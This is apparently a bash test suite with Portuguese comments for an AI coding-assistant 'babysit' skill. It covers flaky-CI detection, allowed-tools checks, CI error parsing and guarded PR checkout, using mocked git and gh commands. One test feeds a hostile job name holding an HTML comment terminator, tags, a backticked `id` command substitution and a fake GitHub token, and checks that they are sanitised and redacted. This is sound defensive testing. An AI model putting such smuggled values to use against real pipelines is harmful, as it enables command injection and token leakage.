[ -z "$(flaky_body dup)" ] || fail "flaky repetido postou de novo o mesmo check+head"
for v in "false false false:other" "true true false:edited" "true false true:min"; do
  read -r a b c <<<"${v%%:*}"
  flaky_scn "dup-${v##*:}" "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")"
  run_flaky "dup-${v##*:}" GH_MOCK_FLAKY_COMMENTS="$(flaky_cm "$a" "$b" "$c")"
  grep -q '^REGISTRO: postado' "$tmp/flaky-dup-${v##*:}.out" || fail "comentário ${v##*:} não deveria contar como registrado: $(flaky_out "dup-${v##*:}")"
done

# marcador de OUTRO head não conta; corpo com CRLF conta
flaky_scn duph "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")"
run_flaky duph GH_MOCK_FLAKY_COMMENTS="$(flaky_cm true false false fedcba9876543210fedcba9876543210fedcba98)"
grep -q '^REGISTRO: postado' "$tmp/flaky-duph.out" || fail "marcador de outro head não deveria contar como registrado: $(flaky_out duph)"
flaky_scn dupcr "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")"
run_flaky dupcr GH_MOCK_FLAKY_COMMENTS="$(flaky_cm true false false "$flaky_head" '\r\n')"
grep -q '^REGISTRO: já registrado' "$tmp/flaky-dupcr.out" || fail "marcador com CRLF deveria contar como registrado: $(flaky_out dupcr)"
[ -z "$(flaky_body dupcr)" ] || fail "marcador com CRLF postou de novo"

# três tentativas: compara a 2 com a 3, não a 1
d="$tmp/flaky-three"; mkdir -p "$d"
printf '{"attempt":3,"status":"completed","conclusion":"success","headSha":"%s","jobs":%s}\n' "$flaky_head" "$(arr "$(fj lint 333 success)")" >"$d/attempt-latest.json"
printf '{"attempt":2,"status":"completed","conclusion":"failure","headSha":"%s","jobs":%s}\n' "$flaky_head" "$(arr "$(fj lint 222 failure)")" >"$d/attempt-2.json"
printf '{"attempt":1,"status":"completed","conclusion":"failure","headSha":"%s","jobs":%s}\n' "$flaky_head" "$(arr "$(fj lint 111 failure)")" >"$d/attempt-1.json"
run_flaky three
grep -q '^FLAKY: lint · job falho 222 (tentativa 2) · job verde 333 (tentativa 3)' "$tmp/flaky-three.out" || fail "3 tentativas deveriam comparar a 2 com a 3: $(flaky_out three)"

# falha NOVA na última (deploy pulado → vermelho): não passa calada
flaky_scn newfail "$(arr "$(fj build 1 failure)" "$(fj deploy 2 skipped)")" "$(arr "$(fj build 9 success)" "$(fj deploy 8 failure)")"
run_flaky newfail
grep -q '^FLAKY: build' "$tmp/flaky-newfail.out" || fail "build deveria ser flaky: $(flaky_out newfail)"
grep -q '^PERSISTE: deploy$' "$tmp/flaky-newfail.out" || fail "falha nova na última passou calada: $(flaky_out newfail)"
# FLAKY e PERSISTE no mesmo run: o registro sai, mas o exit diz que o run segue vermelho
[ "$(cat "$tmp/flaky-newfail.rc")" = 5 ] || fail "FLAKY + PERSISTE deveria sair 5: $(flaky_out newfail)"
grep -q '^REGISTRO: postado' "$tmp/flaky-newfail.out" || fail "FLAKY + PERSISTE deveria registrar o flaky mesmo assim: $(flaky_out newfail)"
# failure → timed_out na última também persiste
flaky_scn lastto "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 timed_out)")"
run_flaky lastto
grep -q '^PERSISTE: lint$' "$tmp/flaky-lastto.out" || fail "timed_out na última deveria ser PERSISTE: $(flaky_out lastto)"
[ "$(flaky_rc lastto)" -eq 5 ] || fail "timed_out na última deveria sair 5: $(flaky_out lastto)"
[ "$(grep -c '^PERSISTE: lint$' "$tmp/flaky-lastto.out")" -eq 1 ] || fail "PERSISTE: lint deveria sair uma vez só: $(flaky_out lastto)"
# job novo que estourou o tempo na última também é falha nova
flaky_scn newto "$(arr "$(fj build 1 failure)")" "$(arr "$(fj build 9 success)" "$(fj deploy 8 timed_out)")"
run_flaky newto
grep -q '^PERSISTE: deploy$' "$tmp/flaky-newto.out" || fail "job novo com timed_out na última passou calado: $(flaky_out newto)"
# vermelho a mais num nome que já casou: o par sai FLAKY, o vermelho que sobra sai PERSISTE
flaky_scn extrared "$(arr "$(fj build 1 failure)" "$(fj build 2 skipped)")" "$(arr "$(fj build 9 success)" "$(fj build 8 failure)")"
run_flaky extrared
grep -q '^FLAKY: build' "$tmp/flaky-extrared.out" || fail "o par deveria sair FLAKY: $(flaky_out extrared)"
grep -q '^PERSISTE: build$' "$tmp/flaky-extrared.out" || fail "vermelho a mais no mesmo nome sumiu: $(flaky_out extrared)"
[ "$(flaky_rc extrared)" -eq 5 ] || fail "vermelho a mais no mesmo nome deveria sair 5: $(flaky_out extrared)"
# tentativa anterior sem job falho: token próprio, não SEM-RERUN
flaky_scn nofail "$(arr "$(fj build 1 success)")" "$(arr "$(fj build 9 success)")"
run_flaky nofail
grep -q '^SEM-FALHA-ANTERIOR:' "$tmp/flaky-nofail.out" || fail "anterior sem falha deveria sair SEM-FALHA-ANTERIOR: $(flaky_out nofail)"
[ "$(flaky_rc nofail)" -eq 5 ] || fail "anterior sem falha deveria sair 5: $(flaky_out nofail)"
# sem sha256sum nem shasum: recusa em vez de marcador vazio
nohash_bin="$tmp/nohash-bin"; mkdir -p "$nohash_bin"
printf '#!/bin/sh\nexit 127\n' >"$nohash_bin/sha256sum"; cp "$nohash_bin/sha256sum" "$nohash_bin/shasum"; chmod +x "$nohash_bin/sha256sum" "$nohash_bin/shasum"
flaky_scn nohash "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")"
run_flaky nohash PATH="$nohash_bin:$flaky_bin:$PATH"
[ "$(flaky_rc nohash)" -eq 4 ] || fail "sem hasher deveria sair 4: $(flaky_out nohash)"
grep -q '^FLAKY-ERRO: sem sha256sum' "$tmp/flaky-nohash.out" || fail "sem hasher sem o token: $(flaky_out nohash)"
[ ! -s "$tmp/flaky-nohash/comment-body.log" ] || fail "sem hasher não deveria postar"
# origin errado: recusa sem escrever
wrong="$tmp/flaky-wrongorigin-repo"; mkdir -p "$wrong"
git -C "$wrong" init -q -b main
git -C "$wrong" remote add origin https://github.com/mallory/demo.git
flaky_scn wrongorigin "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")"
set +e
(cd "$wrong" && env PATH="$flaky_bin:$PATH" GH_MOCK_FLAKY="$tmp/flaky-wrongorigin" GH_MOCK_FLAKY_HEAD="$flaky_head" "$here/flaky.sh" 99 acme/demo 5551234) >"$tmp/flaky-wrongorigin.out" 2>&1
echo "$?" >"$tmp/flaky-wrongorigin.rc"
set -e
[ "$(flaky_rc wrongorigin)" -eq 3 ] || fail "origin errado deveria sair 3: $(flaky_out wrongorigin)"
[ -z "$(flaky_body wrongorigin)" ] || fail "origin errado postou"

# postagem falha: exit 6, e não diz que registrou
flaky_scn postfail "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")"
run_flaky postfail GH_MOCK_FLAKY_POST_FAIL=1
[ "$(flaky_rc postfail)" -eq 6 ] || fail "postagem falha deveria sair 6: $(flaky_out postfail)"
grep -q '^REGISTRO: falha ao postar' "$tmp/flaky-postfail.out" || fail "postagem falha sem a linha REGISTRO: falha: $(flaky_out postfail)"
grep -q '^REGISTRO: postado' "$tmp/flaky-postfail.out" && fail "postagem falha disse que postou"

# nome hostil: sem <>/crase, token falso redigido, sem quebrar o marcador
flaky_tok="ghp_$(printf 'a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8' | head -c 36)"
flaky_evil="x --> <b>\`id\` $flaky_tok"
flaky_scn evil "$(arr "$(fj "$flaky_evil" 111 failure)")" "$(arr "$(fj "$flaky_evil" 222 success)")"
run_flaky evil
[ "$(flaky_rc evil)" -eq 0 ] || fail "nome hostil deveria registrar normalmente: $(flaky_out evil)"
evil_rest=$(flaky_body evil | tail -n +2)
! printf '%s' "$evil_rest" | grep -q '[<>]' || fail "nome do job trouxe <> para o corpo: $evil_rest"
[ "$(flaky_body evil | grep -F '**Flaky**' | tr -cd '`' | wc -c | tr -d ' ')" -eq 4 ] || fail "nome do job trouxe crase para o corpo: $evil_rest"
printf '%s' "$evil_rest" | grep -Fq '[REDACTED' || fail "token falso não foi redigido: $evil_rest"
! printf '%s' "$evil_rest$(flaky_out evil)" | grep -Fq "$flaky_tok" || fail "token falso vazou"

# conclusões: n-1 só conta failure/timed_out; n separa failure (PERSISTE) de cancelled/skipped/ausente (INCONCLUSIVO)
flaky_scn cancel1 "$(arr "$(fj lint 111 cancelled)")" "$(arr "$(fj lint 222 success)")"
run_flaky cancel1
grep -q '^FLAKY' "$tmp/flaky-cancel1.out" && fail "cancelled na tentativa anterior virou flaky: $(flaky_out cancel1)"
[ "$(flaky_rc cancel1)" -eq 5 ] || fail "cancelled na anterior deveria sair 5: $(flaky_out cancel1)"
flaky_scn timedout "$(arr "$(fj lint 111 timed_out)")" "$(arr "$(fj lint 222 success)")"
run_flaky timedout
grep -q '^FLAKY: lint' "$tmp/flaky-timedout.out" || fail "timed_out na anterior deveria contar como falha: $(flaky_out timedout)"
for c in cancelled skipped absent; do
  if [ "$c" = absent ]; then n_jobs='[]'; else n_jobs=$(arr "$(fj lint 222 "$c")"); fi
  flaky_scn "inc-$c" "$(arr "$(fj lint 111 failure)")" "$n_jobs"
  run_flaky "inc-$c"
  grep -q '^INCONCLUSIVO: lint$' "$tmp/flaky-inc-$c.out" || fail "$c na última deveria ser INCONCLUSIVO: $(flaky_out "inc-$c")"
  grep -q '^\(FLAKY\|PERSISTE\)' "$tmp/flaky-inc-$c.out" && fail "$c na última virou FLAKY/PERSISTE: $(flaky_out "inc-$c")"
  [ "$(flaky_rc "inc-$c")" -eq 5 ] || fail "$c na última deveria sair 5"
done

# nome repetido: casa por contagem, job verde não é reutilizado, um comentário por marcador
flaky_scn rep1 "$(arr "$(fj build 1 failure)" "$(fj build 2 failure)")" "$(arr "$(fj build 9 success)" "$(fj build 8 failure)")"
run_flaky rep1
[ "$(grep -c '^FLAKY: build' "$tmp/flaky-rep1.out")" -eq 1 ] || fail "2 falhas e 1 verde do mesmo nome deveriam dar 1 FLAKY: $(flaky_out rep1)"
grep -q '^PERSISTE: build$' "$tmp/flaky-rep1.out" || fail "a falha sem par e ainda vermelha deveria ser PERSISTE: $(flaky_out rep1)"
[ "$(flaky_rc rep1)" -eq 5 ] || fail "FLAKY + PERSISTE no mesmo nome deveria sair 5: $(flaky_out rep1)"
flaky_scn rep2 "$(arr "$(fj build 1 failure)")" "$(arr "$(fj build 9 success)" "$(fj build 8 success)")"
run_flaky rep2
[ "$(grep -c '^FLAKY: build' "$tmp/flaky-rep2.out")" -eq 1 ] || fail "1 falha e 2 verdes deveriam dar 1 FLAKY: $(flaky_out rep2)"
flaky_scn rep3 "$(arr "$(fj build 1 failure)" "$(fj build 2 failure)")" "$(arr "$(fj build 9 success)" "$(fj build 8 success)")"
run_flaky rep3
[ "$(grep -c '^FLAKY: build' "$tmp/flaky-rep3.out")" -eq 2 ] || fail "2 falhas e 2 verdes deveriam dar 2 FLAKY: $(flaky_out rep3)"
[ "$(grep -c '^<!-- groundfast-flaky' "$tmp/flaky-rep3/comment-body.log")" -eq 1 ] || fail "mesmo nome postou mais de um comentário na execução"
flaky_scn rep5 "$(arr "$(fj build 1 failure)" "$(fj build 2 cancelled)")" "$(arr "$(fj build 9 success)" "$(fj build 8 success)")"
run_flaky rep5
[ "$(grep -c '^FLAKY: build' "$tmp/flaky-rep5.out")" -eq 1 ] || fail "cancelled na anterior não é falha: 1 FLAKY esperado: $(flaky_out rep5)"
# matrix com o mesmo nome: o verde carregado da anterior não absorve a falha que se repetiu
flaky_scn carry "$(arr "$(fj build 1 success)" "$(fj build 2 failure)")" "$(arr "$(fj build 1 success)" "$(fj build 3 failure)")"
run_flaky carry
! grep -q '^FLAKY: build' "$tmp/flaky-carry.out" || fail "verde carregado da anterior virou par de falha repetida: $(flaky_out carry)"
grep -q '^PERSISTE: build$' "$tmp/flaky-carry.out" || fail "falha repetida com verde carregado deveria ser PERSISTE: $(flaky_out carry)"
[ "$(cat "$tmp/flaky-carry.rc")" = 5 ] || fail "falha repetida com verde carregado deveria sair 5: $(flaky_out carry)"
# o mesmo com id novo no verde carregado: a contagem decide
flaky_scn carry2 "$(arr "$(fj build 1 success)" "$(fj build 2 failure)")" "$(arr "$(fj build 7 success)" "$(fj build 8 failure)")"
run_flaky carry2
! grep -q '^FLAKY: build' "$tmp/flaky-carry2.out" || fail "verde a mais nenhum, mas saiu FLAKY: $(flaky_out carry2)"
# verde carregado (mesmo id) mais um verde novo: o par é com o novo
flaky_scn carry3 "$(arr "$(fj build 1 success)" "$(fj build 2 failure)")" "$(arr "$(fj build 1 success)" "$(fj build 3 success)")"
run_flaky carry3
grep -q '^FLAKY: build · job falho 2 (tentativa 1) · job verde 3 (tentativa 2)' "$tmp/flaky-carry3.out" || fail "o par deveria ser com o verde novo, não com o carregado: $(flaky_out carry3)"
flaky_scn rep4 "$(arr "$(fj build 1 failure)" "$(fj build 2 failure)")" "$(arr "$(fj build 9 success)" "$(fj build 8 cancelled)")"
run_flaky rep4
grep -q '^INCONCLUSIVO: build$' "$tmp/flaky-rep4.out" || fail "falha sem par e sem vermelho na última deveria ser INCONCLUSIVO: $(flaky_out rep4)"
[ "$(flaky_rc rep4)" -eq 5 ] || fail "FLAKY + INCONCLUSIVO deveria sair 5: $(flaky_out rep4)"

# run de outro head / head ilegível: recusa sem postar
flaky_scn otherhead "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")"
run_flaky otherhead GH_MOCK_FLAKY_HEAD=fedcba9876543210fedcba9876543210fedcba98
[ "$(flaky_rc otherhead)" -eq 4 ] || fail "run de outro head deveria sair 4: $(flaky_out otherhead)"
grep -q '^FLAKY-ERRO: run de outro head' "$tmp/flaky-otherhead.out" || fail "run de outro head sem o token: $(flaky_out otherhead)"
[ -z "$(flaky_body otherhead)" ] || fail "run de outro head postou"
flaky_scn badhead "$(arr "$(fj lint 111 failure)")" "$(arr "$(fj lint 222 success)")" completed abc123
run_flaky badhead
[ "$(flaky_rc badhead)" -eq 4 ] || fail "head do run sem 40 hex deveria sair 4: $(flaky_out badhead)"
grep -q '^FLAKY-ERRO: head do run' "$tmp/flaky-badhead.out" || fail "head do run ilegível sem o token: $(flaky_out badhead)"
[ -z "$(flaky_body badhead)" ] || fail "head ilegível postou"

# truncamento por caractere: 130 'ã' viram 120, UTF-8 válido
flaky_long=$(printf 'ã%.0s' $(seq 1 130))
flaky_scn utf "$(arr "$(fj "$flaky_long" 111 failure)")" "$(arr "$(fj "$flaky_long" 222 success)")"
run_flaky utf
utf_label=$(sed -n 's/^FLAKY: \(.*\) · job falho.*/\1/p' "$tmp/flaky-utf.out")
[ "$(printf '%s' "$utf_label" | jq -Rr 'length')" -eq 120 ] || fail "label deveria ter 120 caracteres: $utf_label"
printf '%s' "$utf_label" | iconv -f UTF-8 -t UTF-8 >/dev/null 2>&1 || fail "label truncado no meio de um caractere UTF-8"
echo "ok flaky"

# 11c. todo script do babysit citado no corpo ou nas references está no allowed-tools do Claude (#140):
# sem a entrada, o host nega a chamada em silêncio e o passo vira letra morta.
babysit_root=$(cd "$here/../../.." && pwd -P)
override="$babysit_root/plugins/claude/overrides/babysit.yaml"
[ -f "$override" ] || fail "override do Claude ausente: $override"
cite_re='scripts/[A-Za-z0-9_][A-Za-z0-9_-]*\.sh'
[ "$(printf 'veja scripts/Foo_9-x.sh e scripts/babysit.test.sh' | grep -oE "$cite_re")" = "scripts/Foo_9-x.sh" ] || fail "a regex de citação não casa nome com maiúscula, dígito, _ ou -, ou casa .test.sh"
cited=$(cat "$here/../SKILL.md" "$here"/../references/*.md | grep -oE "$cite_re" | sort -u)
[ -n "$cited" ] || fail "nenhum script citado no babysit — a regex quebrou"
for ref in $cited; do
  s=${ref#scripts/}
  [ -f "$here/$s" ] || continue  # script da raiz (redact.sh, …), não da skill
  grep -Fq "Bash(\${CLAUDE_SKILL_DIR}/scripts/$s:*)" "$override" || fail "$s é citado no babysit mas falta no allowed-tools de plugins/claude/overrides/babysit.yaml"
done
echo "ok allowed-tools do override"

# 11d. stage.sh recusa argumentos posicionais (lê caminhos só da stdin, nunca de argv).
set +e
timeout 5 "$here/stage.sh" "caminho-em-argv.txt" </dev/null >/dev/null 2>"$tmp/stage-argv.err"
stage_argv_rc=$?
set -e
[ "$stage_argv_rc" -eq 2 ] && grep -Fq 'não de argv' "$tmp/stage-argv.err" \
  || fail "stage.sh com argv: rc $stage_argv_rc (quer 2), stderr: $(cat "$tmp/stage-argv.err")"
echo "ok stage.sh recusa argv"

# 12. ci-cause.sh: over-find de arquivo:linha, sem inventar causa
cause_out=$(printf '%s\n' \
  'error[E0308]: src/main.rs:12:3' \
  '    --> src/main.rs:12:3' \
  'FAIL skills/foo.test.ts(40,2)' \
  'Walkthrough mentions rate limited cache' \
  | "$here/ci-cause.sh")
printf '%s\n' "$cause_out" | grep -Fxq 'src/main.rs:12:3' || fail "ci-cause perdeu rustc: $cause_out"
printf '%s\n' "$cause_out" | grep -Fxq 'skills/foo.test.ts:40' || fail "ci-cause perdeu ts(line,col): $cause_out"
[ "$(printf '%s\n' "$cause_out" | grep -c 'src/main.rs:12:3')" -eq 1 ] || fail "ci-cause não deduplicou"
echo "ok ci-cause"

# checkout-pr.sh: cada guarda para antes de trocar de branch, com o próprio
# motivo, e o caminho feliz deixa a branch do PR em dia com origin. O origin é
# https (o origin-guard exige), então um `git` falso atende só o `fetch origin`
# a partir de um bare local: é a rede que ele finge, como o `gh` falso.
co=$tmp/co
mkdir -p "$co/bin"
git init -q --bare "$co/origin.git"
git -C "$co" init -q -b trunk seed
git -C "$co/seed" -c user.name=t -c user.email=t@t commit -q --allow-empty -m init
git -C "$co/seed" push -q "$co/origin.git" trunk 2>/dev/null
for b in feat/novo feat/ambigua feat/atras feat/diverge; do
  git -C "$co/seed" switch -q -c "$b" trunk
  git -C "$co/seed" -c user.name=t -c user.email=t@t commit -q --allow-empty -m "$b"
  git -C "$co/seed" push -q "$co/origin.git" "$b" 2>/dev/null
done
git clone -q -b trunk "$co/origin.git" "$co/repo"
git -C "$co/repo" remote set-url origin https://github.com/acme/demo.git
git -C "$co/repo" remote set-head origin trunk >/dev/null
# feat/atras local fica um commit atrás; feat/diverge local ganha commit próprio.
git -C "$co/repo" branch -q feat/atras trunk
git -C "$co/repo" branch -q feat/diverge trunk
git -C "$co/repo" switch -q feat/diverge
git -C "$co/repo" -c user.name=t -c user.email=t@t commit -q --allow-empty -m local
git -C "$co/repo" switch -q trunk
real_git=$(type -P git)
cat >"$co/bin/git" <<SH
#!/usr/bin/env bash
if [ "\$1 \$2 \$3" = "fetch origin --" ]; then
  exec "$real_git" fetch "$co/origin.git" "+refs/heads/\$4:refs/remotes/origin/\$4"
fi
case "\$1" in fetch|pull|push|ls-remote|clone) echo "rede no teste: git \$*" >&2; exit 97 ;; esac
exec "$real_git" "\$@"
SH
cat >"$co/bin/gh" <<'SH'
#!/usr/bin/env bash
case "$1 $2" in
  "pr view") [ -n "${CO_GH_FAIL:-}" ] && { echo "$CO_GH_FAIL" >&2; exit 1; }; printf '%s\n' "$CO_META" ;;
  *) exit 9 ;;
esac
SH
chmod +x "$co/bin/git" "$co/bin/gh"
co_run() {  # <nome> <rc> <trecho esperado na saída> <branch esperada depois> <meta>
  local rc now
  set +e
  (cd "$co/repo" && env PATH="$co/bin:$PATH" CO_META="$5" "$here/checkout-pr.sh" 7 acme/demo) >"$co/out" 2>&1
  rc=$?
  set -e
  now=$(git -C "$co/repo" branch --show-current)
  if [ "$rc" -ne "$2" ] || ! grep -Fq -- "$3" "$co/out" || [ "$now" != "$4" ]; then
    fail "checkout-pr $1: rc $rc (quer $2), branch $now (quer $4), saída: $(cat "$co/out")"
  fi
}
co_run fechado   3 'está CLOSED'                    trunk "$(printf 'CLOSED\tfalse\tfeat/novo')"
co_run fork      3 'PR de fork'                     trunk "$(printf 'OPEN\ttrue\tfeat/novo')"
co_run vazio     4 'headRefName vazio'              trunk "$(printf 'OPEN\tfalse\t')"
for b in main master develop trunk; do
  co_run "protegida $b" 3 "head branch é protegida ($b)" trunk "$(printf 'OPEN\tfalse\t%s' "$b")"
done
: >"$co/repo/sujo"
co_run sujo      3 'working tree suja'              trunk "$(printf 'OPEN\tfalse\tfeat/novo')"
rm -f "$co/repo/sujo"
co_run sem-ref   4 'git fetch de feat/sumiu falhou' trunk "$(printf 'OPEN\tfalse\tfeat/sumiu')"
CO_GH_FAIL='HTTP 502' co_run gh-falhou 4 'gh pr view falhou: HTTP 502' trunk ''
co_run diverge   3 'feat/diverge divergiu de origin' feat/diverge "$(printf 'OPEN\tfalse\tfeat/diverge')"
git -C "$co/repo" switch -q trunk
co_run atras     0 'na branch do PR #7: feat/atras'  feat/atras "$(printf 'OPEN\tfalse\tfeat/atras')"
[ "$(git -C "$co/repo" rev-parse HEAD)" = "$(git -C "$co/origin.git" rev-parse feat/atras)" ] \
  || fail "checkout-pr atras: branch local não avançou até origin"
git -C "$co/repo" switch -q trunk
co_run novo      0 'na branch do PR #7: feat/novo'   feat/novo "$(printf 'OPEN\tfalse\tfeat/novo')"
[ "$(git -C "$co/repo" rev-parse --abbrev-ref '@{u}' 2>/dev/null)" = origin/feat/novo ] \
  || fail "checkout-pr novo: branch criada sem rastrear origin/feat/novo"
# Clone de fork: `upstream` também tem a branch, o switch por nome não adivinha
# o remote e o script cria a branch rastreando origin, não a partir do HEAD.
git -C "$co/repo" switch -q trunk
git -C "$co/repo" remote add upstream https://github.com/outra/demo.git
git -C "$co/repo" update-ref refs/remotes/upstream/feat/ambigua trunk
co_run ambigua   0 'na branch do PR #7: feat/ambigua' feat/ambigua "$(printf 'OPEN\tfalse\tfeat/ambigua')"
[ "$(git -C "$co/repo" rev-parse --abbrev-ref '@{u}' 2>/dev/null)" = origin/feat/ambigua ] \
  || fail "checkout-pr ambigua: branch criada sem rastrear origin/feat/ambigua"
echo "ok checkout-pr"

echo "babysit.test.sh: PASS"
